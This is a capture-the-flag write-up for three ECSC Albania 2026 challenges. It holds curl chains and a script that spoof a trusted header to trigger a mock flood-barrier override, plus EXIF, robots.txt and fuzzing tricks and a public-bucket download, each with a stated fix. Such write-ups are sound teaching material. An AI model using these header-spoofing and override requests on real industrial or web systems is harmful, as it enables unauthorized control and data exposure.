<div align="center">

<img src="assets/banner.svg" alt="A flood canal with a sluice gate that lifts, animated, and the title Ruhr Web plus Cloud" width="100%">

<br>

![Event](https://img.shields.io/badge/ECSC%20ALBANIA-2026-2dd4ff?style=for-the-badge&labelColor=04141a)
![Solved](https://img.shields.io/badge/SOLVED-3%20CHALLENGES-ffd23f?style=for-the-badge&labelColor=04141a)
![Score](https://img.shields.io/badge/POINTS-550-4ade80?style=for-the-badge&labelColor=04141a)
![Web](https://img.shields.io/badge/WEB-TRUSTED%20HEADER%20%C2%B7%20EXIF%20%C2%B7%20ROBOTS-ff8a3d?style=for-the-badge&labelColor=04141a)
![Cloud](https://img.shields.io/badge/CLOUD-PUBLIC%20BUCKET-ff5470?style=for-the-badge&labelColor=04141a)

**Three services, three small mistakes: a header that the client decides, a flag split in two halves, and a bucket that lists its own backup.**

</div>

---

## 🏁 Captured flags

| # | Challenge | Category | Points | Solves | Flag |
|:-:|---|---|---:|---:|---|
| 1 | Flutsteuerung | Web / ICS | 250 | 11 | `ECSC_AL{4644640ec5524b23b8a63b4d29ce7a4e}` |
| 2 | Willkommen | Web / Misc | 150 | 9 | `ECSC_AL{40b799b85c114ffc80fbb67003ad0af6}` |
| 3 | Leaky Bucket | Cloud Security | 150 | 15 | `ECSC_AL{85bd74a3723d43988a07b0f34afa2454}` |
| | **Total** | | **550** | | |

**Competition:** ECSC Albania 2026, Operation Ruhr-of-Engagement. **Date:** 8 and 9 June 2026.

> [!NOTE]
> The images are re-created against a local copy of the services. The [notes and limits](#-notes-and-limits) say exactly what that means and what I re-ran.

---

## 📑 Contents

1. [Flutsteuerung (Web / ICS, 250)](#1--flutsteuerung-web--ics-250-points)
2. [Willkommen (Web / Misc, 150)](#2--willkommen-web--misc-150-points)
3. [Leaky Bucket (Cloud Security, 150)](#3--leaky-bucket-cloud-security-150-points)
4. [How I checked it](#4--how-i-checked-it)
5. [Notes and limits](#-notes-and-limits)

---

## 1. 🌊 Flutsteuerung (Web / ICS, 250 points)

**Flag:** `ECSC_AL{4644640ec5524b23b8a63b4d29ce7a4e}`

**Description:** Ruhr canal flood management system with an HTTP interface for remote valve control.

<div align="center">
<img src="assets/trusted-header.svg" alt="The four requests of the chain, and the same request with and without the X-Operator-Level header" width="100%">
</div>

### Step 1: the HTML source

The HTML source of the main page has a comment with a maintenance notice, which shows the header that the system trusts: `X-Operator-Level: CHIEF-ENGINEER`.

```bash
curl -s http://ctf.ecsc.al:28075/
```

![The page source with the maintenance comment](images/01_flut_source.png)

### Step 2: the JWT

`GET /api/commands` returns a JWT. The payload contains a classified command. The screenshot decodes it with:

```bash
curl -s http://ctf.ecsc.al:28075/api/commands | jq -r .token | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo
```

| Part of the pipeline | What it does |
|---|---|
| `jq -r .token` | takes the `token` field from the JSON, without quotes |
| `cut -d. -f2` | a JWT is `header.payload.signature`, so the second part between the dots is the payload |
| `tr '_-' '/+'` | JWT uses base64url (`_` and `-`), and `base64 -d` wants the normal alphabet (`/` and `+`) |
| `base64 -d 2>/dev/null` | decodes it; the error output is hidden, because the padding `=` is missing in a JWT |

![The decoded payload with the command](images/02_flut_token.png)

The payload is `{"sub": "scada-gw", "cmd": "RUHR-OVERRIDE: Initiate Flood Barrier Emergency Protocol Zeta-9"}`. The `cmd` value is the command that the next requests send.

### Step 3: finding the endpoints

Fuzzing the API paths found `/api/execute` (200 OK). There is no screenshot of this step, and I did not re-create it.

### Step 4 and 5: the session and the override

A POST to `/api/execute` with the header `X-Operator-Level: CHIEF-ENGINEER` returns a `session_token` and sets the cookie `operator_session`. The cookie is then used for a POST to `/api/scada/emergency-override`.

```bash
TOKEN=$(curl -s http://ctf.ecsc.al:28075/api/commands | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")

SESSION=$(curl -s -c cookies.txt http://ctf.ecsc.al:28075/api/execute \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Operator-Level: CHIEF-ENGINEER" \
  -H "Content-Type: application/json" \
  -d '{"command":"RUHR-OVERRIDE: Initiate Flood Barrier Emergency Protocol Zeta-9"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['session_token'])")

curl -s -c cookies.txt -b cookies.txt http://ctf.ecsc.al:28075/api/scada/emergency-override \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Operator-Level: CHIEF-ENGINEER" \
  -H "Content-Type: application/json" \
  -d '{"command":"RUHR-OVERRIDE: Initiate Flood Barrier Emergency Protocol Zeta-9"}'
```

How the script works:

| Flag of `curl` | Meaning |
|---|---|
| `-c cookies.txt` | writes the cookies that the server sets (`operator_session`) into a file |
| `-b cookies.txt` | sends those cookies back in the next request |
| `-H "Authorization: Bearer $TOKEN"` | the JWT from step 2 |
| `-H "X-Operator-Level: CHIEF-ENGINEER"` | the header from the page comment |
| `-d '{"command": ...}'` | the command from the JWT payload |

The variable `SESSION` holds the `session_token`, but it is the cookie file that carries the session into the last request. The script is `scripts/exploit_flut.sh`:

```bash
bash exploit_flut.sh ctf.ecsc.al:28075
```

![override engaged and the flag](images/03_flut_flag.png)

> [!IMPORTANT]
> **Root cause:** the access level is decided by a header that the client controls. **Fix:** decide the operator level on the server from the authenticated identity, never from a request header.

---

## 2. 🖼️ Willkommen (Web / Misc, 150 points)

**Flag:** `ECSC_AL{40b799b85c114ffc80fbb67003ad0af6}`

**Description:** Welcome portal for ECSC 2026. The flag is hidden somewhere on the site.

<div align="center">
<img src="assets/two-halves.svg" alt="The two halves of the flag, one from notes.txt and one from the EXIF Artist field, joined" width="100%">
</div>

### Step 1: the picture

Download `ruhr.jpg` and read the EXIF data. The Artist field has the second part of the flag: `4ffc80fbb67003ad0af6}`.

```bash
wget http://ctf.ecsc.al:28093/ruhr.jpg
exiftool ruhr.jpg | grep -i "artist\|comment"
```

![The Artist field of the picture](images/04_will_exif.png)

### Step 2: robots.txt and the hidden directory

`robots.txt` shows a hidden directory: `Disallow: /secret-kohlekeller/`. Fuzzing this directory finds `notes.txt`:

```bash
curl -s http://ctf.ecsc.al:28093/robots.txt
ffuf -u http://ctf.ecsc.al:28093/secret-kohlekeller/FUZZ \
  -w /usr/share/wordlists/dirb/common.txt -e .txt -mc 200
```

| Option of `ffuf` | Meaning |
|---|---|
| `-u .../FUZZ` | the place where every word of the list is put |
| `-w` | the word list |
| `-e .txt` | also try every word with `.txt` added |
| `-mc 200` | show only answers with status 200 |

![robots.txt and the hit for notes.txt](images/05_will_robots.png)

### Step 3: notes.txt

`notes.txt` is base64 and gives the first part, `ECSC_AL{40b799b85c11`:

```bash
echo "RUNTQ19BTHs0MGI3OTliODVjMTE=" | base64 -d
```

### Step 4: joining the two parts

The two parts together are the flag. The screenshot does it in one line, with `awk -F': '` to cut the value of the Artist field after the colon:

```bash
P1=$(curl -s http://ctf.ecsc.al:28093/secret-kohlekeller/notes.txt | base64 -d); P2=$(python3 exif_dump.py ruhr.jpg | awk -F': ' '/Artist/{print $2}'); echo "$P1"; echo "$P2"; echo "$P1$P2"
```

![The two halves and the whole flag](images/06_will_flag.png)

| Half | Value | Length |
|---|---|---:|
| first, from `notes.txt` | `ECSC_AL{40b799b85c11` | 20 |
| second, from the Artist field | `4ffc80fbb67003ad0af6}` | 21 |
| whole | `ECSC_AL{40b799b85c114ffc80fbb67003ad0af6}` | 41 |

---

## 3. 🪣 Leaky Bucket (Cloud Security, 150 points)

**Flag:** `ECSC_AL{85bd74a3723d43988a07b0f34afa2454}`

**Description:** S3-style object storage misconfiguration. The RuhrCloud GmbH bucket is public.

<div align="center">
<img src="assets/leaky-bucket.svg" alt="The public bucket, its listing with the backup file, and the downloaded flag" width="100%">
</div>

### Step 1: the listing

`/assets/` has directory listing enabled (a misconfigured bucket). The listing shows the file `backup_confidential_2026.txt.bak`.

```bash
curl -s http://ctf.ecsc.al:28147/assets/
```

![The index of /assets/ with the backup file](images/07_leaky_listing.png)

### Step 2: the download

Download it directly:

```bash
curl -s http://ctf.ecsc.al:28147/assets/backup_confidential_2026.txt.bak
```

![The backup file with the flag](images/08_leaky_flag.png)

> [!IMPORTANT]
> **Fix:** turn off directory listing and public read access, and do not keep backup files in a public path.

---

## 4. ✔️ How I checked it

I ran the three services as my own local copy (`scripts/mock_site.py`, listening on `127.0.0.1` with the same ports as in the commands) and repeated every step with the commands of this document.

| Step | Result |
|---|---|
| Flutsteuerung, page source | the comment with `X-Operator-Level: CHIEF-ENGINEER` is returned |
| JWT payload, `cut` + `tr` + `base64 -d` | `{"sub": "scada-gw", "cmd": "RUHR-OVERRIDE: Initiate Flood Barrier Emergency Protocol Zeta-9"}` |
| `POST /api/execute` without the header, or with `GUEST` | `403` both times |
| override without the cookie | `401 no operator session` |
| `scripts/exploit_flut.sh` | `{"status": "override engaged", "flag": "ECSC_AL{4644640ec5524b23b8a63b4d29ce7a4e}"}` |
| EXIF dump | `Artist : 4ffc80fbb67003ad0af6}` |
| `dirfuzz.py` with `words.txt` and `.txt` | `notes.txt [Status: 200, Size: 29]` after `requests sent: 38` (19 words, each with and without `.txt`) |
| base64 of `notes.txt`, then joined with the Artist value | `ECSC_AL{40b799b85c114ffc80fbb67003ad0af6}` |
| listing and download of the `.bak` file | `flag: ECSC_AL{85bd74a3723d43988a07b0f34afa2454}` |

The numbers fit together: `notes.txt` has 28 characters of base64 and a line break, 29 bytes, which is the size in image 05, and the two halves have 20 and 21 characters, 41 in total.

---

## 📝 Notes and limits

- **The original servers were not available when I made the images, so these are not captures from the competition.**
  - All requests ran against a small local server (`scripts/mock_site.py`) that I wrote from my notes. It has the same paths, headers, cookie and files as in the notes. The JWT, the session value, the page text and the picture are my own. The flags are the ones from the notes, so a run against my copy does not prove them. In the images the host name is replaced with `ctf.ecsc.al` for readability, but the runs were local.
  - `exiftool` and `ffuf` were not installed in my environment. For the EXIF step I used a small script (`exif_dump.py`) and for the fuzzing step a small script (`dirfuzz.py` with a short word list), and the images show these scripts as the command. The `exiftool` and `ffuf` commands in the text are the ones from the competition.
  - `ruhr.jpg` is a plain picture that I made, with the Artist field set to the value from the notes.
  - The Kali terminal look is a template.
- **What my local copy checks:** only that the header `Authorization` starts with `Bearer`, that the header `X-Operator-Level` has the right value, and that the cookie `operator_session` is present. It does not verify the signature of the JWT or the value of the session. The real server may check more or less than this, so a run against my copy shows the logic of the attack, not the behaviour of the real server.
- Step 3 of Flutsteuerung (finding `/api/execute` by fuzzing) has no screenshot and was not re-created.
- While re-running I had to work around three things in my Windows setup, none of which touches the content: `jq` and `wget` were missing (I took the token with Python and downloaded the picture with `curl -o`), `python3` is not the name of the interpreter there (a one-line wrapper), and the local server needs the Pillow library to write the EXIF field (`pip install pillow`).
- `make_shots.py`, the script that draws the images, is not included, because it only renders pictures and holds paths of my machine.
- All images are included unchanged.

**Scripts:** `mock_site.py`, `exploit_flut.sh`, `exif_dump.py`, `dirfuzz.py`, `words.txt`, plus `assets/make_assets.py` (the graphics) added here.

---

<div align="center">

<sub>exploitcartel ⚡ trust the identity, not the header</sub>

</div>
